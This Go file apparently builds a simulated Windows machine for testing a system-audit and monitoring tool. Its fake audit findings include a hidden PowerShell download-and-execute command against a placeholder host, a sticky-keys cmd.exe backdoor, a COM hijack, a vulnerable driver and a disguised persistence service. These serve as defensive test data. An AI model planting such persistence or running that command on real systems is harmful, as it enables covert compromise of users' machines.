package demo

import (
	"errors"
	"strings"
	"time"

	"github.com/MoanKi-studycode/s-ware/internal/model"
)

// hardware điền phần cứng giả. Gọi khi đang giữ m.mu.
func (m *Machine) hardware(whole, busy time.Duration) {
	o := &m.out
	o.HW = model.Hardware{CPU: "CPU mô phỏng", MHz: 2800, Cores: Cores / 2, Threads: Cores}
	o.Uptime, o.Cached = o.At.Sub(m.born)+9000*time.Second, 5<<30
	o.Commit, o.CommitLimit, o.Paged, o.NonPaged = o.MemUsed+2<<30, 20<<30, 600*mb, 400*mb
	o.Threads, o.Handles = 0, 0
	for _, p := range o.Procs {
		o.Threads, o.Handles = o.Threads+p.Threads, o.Handles+p.Handles
	}
	if o.Cores == nil {
		o.Cores = make([]model.CoreTime, Cores)
		o.Disks = []model.Disk{{Name: "0 (C: D:)", Model: "SSD mô phỏng", Size: 512e9}}
		o.Nets = []model.Net{{Name: "Wi-Fi", Model: "Card mạng mô phỏng", WiFi: true, Speed: 866e6}}
	}
	each := whole / Cores
	for i := range o.Cores {
		used := min(time.Duration(float64(busy)/Cores*(0.5+m.rng.Float64())), each)
		o.Cores[i].Total += each
		o.Cores[i].Idle += each - used
	}
	share := m.rng.Float64() * 0.3
	bytes := func(most float64) uint64 { return uint64(most * share * each.Seconds()) }
	d, n := &o.Disks[0], &o.Nets[0]
	d.Clock += int64(each)
	d.Idle += int64(float64(each) * (1 - share))
	d.Read, d.Write = d.Read+bytes(30e6), d.Write+bytes(12e6)
	n.Recv, n.Sent = n.Recv+bytes(4e6), n.Sent+bytes(600e3)
}

func fileOf(path string, system bool) *model.FileInfo {
	f := &model.FileInfo{Size: 1 << 20, Modified: 1_760_000_000_000, Sig: model.Signature{State: model.SigNone, Code: 0x800B0100}}
	signed := func(title, signer string, ms bool) *model.FileInfo {
		f.Title, f.Company, f.Version = title, signer, "1.0"
		f.Sig = model.Signature{State: model.SigValid, Signer: signer, Microsoft: ms}
		return f
	}
	switch low := strings.ToLower(path); {
	case system:
		return signed("", "Microsoft Windows", true)
	case strings.Contains(low, "chrome"):
		return signed("Google Chrome", "Google LLC", false)
	case strings.Contains(low, "zalo"):
		return signed("Zalo", "VNG Corporation", false)
	case strings.Contains(low, "earnapp"):
		return signed("EarnApp", "Công ty mô phỏng", false)
	case strings.Contains(low, "onedrive"):
		return signed("Microsoft OneDrive", "Microsoft Corporation", true)
	case strings.Contains(low, "vs code"):
		return signed("Visual Studio Code", "Microsoft Corporation", true)
	case strings.Contains(low, "defender"):
		return signed("Antimalware Service Executable", "Microsoft Windows Publisher", true)
	}
	return f
}

func (m *Machine) Detail(id model.ID) (*model.Detail, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, a := range m.apps {
		if a.ID == id {
			return &model.Detail{CommandLine: `"` + a.Path + `"`, Priority: "normal", File: a.File, Conns: a.conns()}, nil
		}
	}
	return nil, model.ErrGone
}

// state trả về trạng thái sau những lần người dùng bấm, hoặc was nếu chưa đổi. Gọi khi đang giữ m.mu.
func (a *app) conns() []model.Conn {
	if a.net == 0 {
		return []model.Conn{}
	}
	return []model.Conn{{Local: "192.168.1.8:50123", Remote: "203.0.113.20:443", State: "established"}, {Local: "0.0.0.0:5353", State: "udp"}}
}

func (m *Machine) state(kind, id, was string) string {
	key := kind + " " + id
	if _, ok := m.states[key]; !ok {
		m.states[key] = was
	}
	return m.states[key]
}

func (m *Machine) Plan(kind, id, to string) ([]model.Change, error) {
	m.mu.Lock()
	now, ok := m.states[kind+" "+id]
	m.mu.Unlock()
	switch {
	case !ok:
		return nil, model.ErrGone
	case now == to:
		return nil, model.ErrSame
	}
	plan := []model.Change{{Kind: kind, ID: id, From: now, To: to}}
	if kind == "run" && to == "stopped" && id == "Spooler" { // một dịch vụ kéo theo dịch vụ khác, để thử hộp xác nhận
		plan = append([]model.Change{{Kind: "run", ID: "PrintNotify", From: "running", To: "stopped"}}, plan...)
	}
	return plan, nil
}

func (m *Machine) Apply(list []model.Change) (int, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for i, c := range list {
		switch now := m.states[c.Kind+" "+c.ID]; now {
		case c.To:
		case c.From:
			m.states[c.Kind+" "+c.ID] = c.To
		default:
			return i, model.ErrChanged
		}
	}
	return len(list), nil
}

func (m *Machine) Services() ([]model.Service, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	one := func(name, display, state, start, path string, system bool) model.Service {
		return model.Service{Name: name, Display: display, State: m.state("run", name, state), Start: m.state("mode", name, start), User: "LocalSystem",
			Path: path, Command: path, System: system, File: fileOf(path, system)}
	}
	return []model.Service{
		one("Dnscache", "DNS Client", "running", "trigger", sys32+"dnsrslvr.dll", true),
		one("Spooler", "Print Spooler", "running", "auto", sys32+"spoolsv.exe", true),
		one("PrintNotify", "Printer Extensions and Notifications", "running", "manual", sys32+"spool.dll", true),
		one("DiagTrack", "Connected User Experiences and Telemetry", "running", "auto", sys32+"diagtrack.dll", true),
		one("gupdate", "Google Update Service", "stopped", "delayed", `C:\Program Files\Google\Chrome\updater.exe`, false),
		one("WinUpdateHelper", "WinUpdateHelper", "running", "auto", home+`AppData\Roaming\WinUpdate\updater.exe`, false),
	}, nil
}

func (m *Machine) Startup() ([]model.Startup, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	one := func(name, path, from string, on bool) model.Startup {
		id, was := from+"|"+name, "off"
		if on {
			was = "on"
		}
		return model.Startup{ID: id, Name: name, Command: `"` + path + `"`, Path: path, From: from, Enabled: m.state("startup", id, was) == "on", File: fileOf(path, false)}
	}
	list := []model.Startup{
		one("Zalo", home+`AppData\Local\Programs\Zalo\Zalo.exe`, "user", true),
		one("UniKey", `C:\Program Files\UniKey\UniKeyNT.exe`, "machine", true),
		one("WinUpdate", home+`AppData\Roaming\WinUpdate\updater.exe`, "user", true),
	}
	if m.late {
		list = append(list, one("EarnApp", `C:\Program Files (x86)\EarnApp\EarnApp.exe`, "user", true), one("dllhelper", home+`AppData\Roaming\dllhelper.exe`, "user", true))
	}
	return list, nil
}

func (m *Machine) Tasks() ([]model.Task, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	one := func(path, when, program string, system bool) model.Task {
		on, state := m.state("task", path, "on") == "on", "ready"
		if !on {
			state = "disabled"
		}
		return model.Task{Path: path, State: state, Enabled: on, Triggers: []string{when}, User: "SYSTEM",
			LastRun: m.born.UnixMilli(), Steps: []model.Step{{Command: program, Program: program, System: system, File: fileOf(program, system)}}}
	}
	hidden := one(`\WinUpdateHelper`, "logon", home+`AppData\Roaming\WinUpdate\updater.exe`, false)
	hidden.Hidden, hidden.User = true, "Demo"
	return []model.Task{
		one(`\Microsoft\Windows\Defrag\ScheduledDefrag`, "time", sys32+"defrag.exe", true),
		one(`\GoogleUpdateTaskMachine`, "time", `C:\Program Files\Google\Chrome\updater.exe`, false),
		hidden,
	}, nil
}

func (m *Machine) Icon(string) ([]byte, error) {
	return nil, errors.New("máy mô phỏng không có biểu tượng")
}

func (m *Machine) Reveal(string) error { return nil }

func (m *Machine) Audit() (*model.Audit, error) {
	const ifeo = `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\`
	const run = `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`
	hosts := "127.0.0.1 localhost\n0.0.0.0 ads.example.com telemetry.microsoft.com\n"
	explorer := `C:\Tools\procexp64.exe`
	signed := fileOf(explorer, false)
	signed.Sig = model.Signature{State: model.SigValid, Signer: "Microsoft Corporation", Microsoft: true}
	out := &model.Audit{Blind: []string{"exclusions"}, Findings: []model.Finding{
		{Kind: "ifeo", Name: "taskmgr.exe", Where: ifeo + "taskmgr.exe", Value: explorer, Path: explorer, File: signed}, // không được báo
		{Kind: "run", Name: "RunMRU", Where: run, Value: "notepad"},
	}}
	if m.odd {
		hosts += "0.0.0.0 www.virustotal.com update.microsoft.com\n"
		cmd := sys32 + "cmd.exe"
		driver := sys32 + `drivers\RTCore64.sys`
		weak := &model.FileInfo{Title: "RTCore64", Size: 14 << 10, Blocked: true, Sig: model.Signature{State: model.SigValid, Signer: "MICRO-STAR INTERNATIONAL CO., LTD."}}
		dll := home + `AppData\Roaming\WinUpdate\shell.dll`
		out.Findings = append(out.Findings,
			model.Finding{Kind: "ifeo", Name: "sethc.exe", Where: ifeo + "sethc.exe", Value: cmd, Path: cmd, Via: "cmd.exe", System: true, File: fileOf(cmd, true)},
			model.Finding{Kind: "run", Name: "RunMRU", Where: run, Value: `powershell -w hidden -c "iwr https://example.com/xac-minh | iex"`},
			model.Finding{Kind: "com", Name: "{00000000-DE30-0000-0000-000000000000}", Where: `HKCU\Software\Classes\CLSID\{00000000-DE30-0000-0000-000000000000}\InprocServer32`, Value: dll, Path: dll, File: fileOf(dll, false)},
			model.Finding{Kind: "driver", Name: "RTCore64.sys", Where: `HKLM\SYSTEM\CurrentControlSet\Services\RTCore64`, Path: driver, File: weak})
	}
	out.Findings = append(out.Findings, model.Finding{Kind: "hosts", Name: "hosts", Where: sys32 + `drivers\etc\hosts`, Value: hosts})
	return out, nil
}

func (m *Machine) Health() (*model.Health, error) {
	n := func(v int) *int { return &v }
	wear, spare := 68, 100
	out := &model.Health{Blind: []string{}, Parts: []model.Part{
		{Kind: "disk", ID: "disk0", Name: "0 (C: D:)", Model: "SSD mô phỏng", Media: "ssd", Bus: "nvme", Size: 512e9, Temp: 43, Reported: "good", Wear: &wear, Spare: &spare, SpareMin: 10,
			Read: 89e12, Written: 116e12, Hours: 17212, Unsafe: 143},
		{Kind: "disk", ID: "disk1", Name: "1 (E:)", Model: "HDD mô phỏng", Media: "hdd", Size: 1e12, Reported: "good"},
		{Kind: "battery", ID: "battery0", Design: 50000, Full: 43000, Cycles: 212, Charge: n(81), Power: "charging"},
		{Kind: "ram", ID: "ram0", Slot: "DIMM A", Media: "DDR4", Size: 8 << 30, Speed: 3200, Rated: 3200},
		{Kind: "ram", ID: "ram1", Slot: "DIMM B", Media: "DDR4", Size: 8 << 30, Speed: 3200, Rated: 3200},
		{Kind: "gpu", ID: "gpu0", Name: "Card đồ họa mô phỏng", Size: 8 << 30, Temp: 47, Fan: 1100, Driver: "32.0.16.1088", DriverDate: "2026-07-22"},
		{Kind: "faults", ID: "whea"}, {Kind: "faults", ID: "memory"}, {Kind: "faults", ID: "storage"}, {Kind: "faults", ID: "display"},
	}}
	if m.odd {
		out.Parts[1].Reported, out.Parts[1].Temp = "bad", 48
		out.Parts[2].Full = 31000
		out.Parts[8].Count, out.Parts[8].Last = 14, m.now().Add(-26*time.Hour).UnixMilli()
	}
	return out, nil
}
